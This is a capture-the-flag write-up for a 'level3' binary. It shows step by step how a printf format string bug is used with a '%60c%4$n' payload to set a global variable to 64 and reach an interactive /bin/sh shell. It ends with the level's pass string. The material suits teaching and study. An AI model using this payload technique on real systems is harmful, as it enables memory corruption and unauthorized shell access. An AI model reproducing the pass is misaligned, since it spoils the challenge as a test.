# Intro

This guide describes the process used to exploit a **format string vulnerability** in the `level3` executable. The vulnerability allows arbitrary memory modification using the `%n` format specifier in `printf`, ultimately leading to execution of `system("/bin/sh")`.

# Exploit

The `level3` binary contains a format string vulnerability inside a function that passes user input directly to `printf` without specifying a format string.

This allows an attacker to:

- read stack memory
- locate argument offsets
- write to arbitrary memory addresses using `%n`

The goal is to modify a global variable stored at `0x0804988c` so that its value becomes `64`, triggering a successful branch to `system("/bin/sh")`.

---

# Type of Exploit

## Format String Vulnerability

The vulnerability occurs because `printf` is called with user-controlled input:

```c
printf(buffer);
```

Instead of:

```c
printf("%s", buffer);
```

This allows format specifiers such as:

- `%x` → read stack values
- `%s` → read memory
- `%n` → write number of printed bytes to memory

---

# Step by Step

## Step 0 – Inspect Program Behavior

The first task is to understand how user input is handled.

Relevant code:

```bash
objdump -s -j .rodata ./level3
```

Output:

```bash
Contents of section .rodata:
 80485f8 03000000 01000200 57616974 20776861  ........Wait wha
 8048608 743f210a 002f6269 6e2f7368 00        t?!../bin/sh.  
```
and

```bash
objdump -d ./level3
```

Output (shortened):

```asm
080484a4 <v>:
80484be: lea -0x208(%ebp),%eax
80484c7: call fgets@plt

80484d2: mov %eax,(%esp)
80484d5: call printf@plt
```

The programm takes the user input using `fgets()`, then passes it directly into `printf()` argument. So instead of using it as `printf("%s", buf);` it uses `printf(buf);` which gives us the possibility of reading and writing to stack and memory.

The program:

Reads user input with fgets().
Stores it in a local buffer.
Passes the buffer directly to printf().

This immediately indicates a format string vulnerability.

Further inspection reveals the following condition:

```asm
80484da: mov 0x804988c,%eax
80484df: cmp $0x40,%eax
80484e2: jne 8048518
```

Disassembly shows (shortend/summarized):

```asm
call fgets
call printf        ; vulnerable usage
cmp  $0x40, 0x0804988c
jne leave
call system("/bin/sh")
```

The goal is to modify the value at the following address:

```text
0x0804988c = 64 (0x40)
```

---

## Step 1 – Identify Stack Offset

The stack layout is analyzed using controlled input:

Example input:

```text
AAAA.%x.%x.%x.%x.%x
```

Observed output:

```text
AAAA.200.b7fd1ac0.b7ff37d0.41414141
```

The value `41414141` corresponds to `"AAAA"` and appears at position 4.

This confirms that the correct stack offset is:

```text
4
```
This means user-controlled data is treated as argument number four by printf().

---

## Step 2 – Identify Target Address

The target variable is identified from the disassembly:

```asm
80484da: mov 0x804988c,%eax
80484df: cmp $0x40,%eax
```

Inspection in GDB confirms:

```gdb
x/wx 0x804988c
```

Output:

```gdb
0x804988c <m>: 0x00000000
```

Thus:

```text
Target Variable: m
Address: 0x0804988c
Required Value: 64 (0x40)
```

---

## Step 3 – Convert Address to Little-Endian

Because the binary uses the `elf32-i386` architecture, the address must be encoded in little-endian format:

| Address | Encoding |
|---|---|
| `0x0804988c` | `\x8c\x98\x04\x08` |

---

## Step 4 – Calculate Required Write Value

The target value is:

```text
64
```

Since the address itself (`\x8c\x98\x04\x08`) contributes 4 bytes to the output, the remaining padding required is `60 characters`.

Therefore:

```text
Desired Total = 64
Already Printed = 4
Remaining = 60
```

This is achieved using:

```text
%60c
```

before `%n` executes.

---

## Step 5 – Construct Format String Payload

The payload is constructed using:

| Component | Purpose |
|---|---|
| `\x8c\x98\x04\x08` | Target `m` memory address |
| `%60c` | Pads output to reach 64 characters |
| `%4$n` | Writes number of printed characters to 4th argument |

Final payload:

```text
\x8c\x98\x04\x08%60c%4$n
```

Result:

```bash
*(int *)0x0804988c = 64;
```

or

```C
m = 64;
```

---

## Step 6 – Execute the Exploit

The payload is delivered to the program while keeping the input stream open using `cat`.

```bash
(python -c 'print("\x8c\x98\x04\x08" + "%60c" + "%4$n")'; cat) | ./level3
```

After execution, the variable m contains:

```text
0x00000040
```

which satisfies the program's condition.

The execution flow continues into the success branch and reaches:

```C
system("/bin/sh");
```

resulting in an interactive shell.

# Why the Exploit Works

The exploit succeeds because:

- `printf` uses user-controlled format strings
- `%n` allows arbitrary memory writes
- stack arguments can be controlled via input
- no input sanitization is performed

The %n specifier is particularly dangerous because it performs a memory write. By:

1. Placing the address of m at the beginning of the payload,
2. Determining the correct stack offset (4),
3. Printing exactly 64 characters,
4. Executing %4$n,

the attacker forces:

```C
m = 64;
```

The subsequent comparison:

```C
if (m == 64)
```
evaluates to true, allowing execution to enter the privileged code path and spawn a shell.

This challenge demonstrates how format string vulnerabilities can be used not only for information disclosure but also for arbitrary memory modification and control-flow manipulation.


# Pass

```
b209ea91ad69ef36f2cf0fcbbc24c739fd10464cf545b20bea8572ebdc3c36fa
```


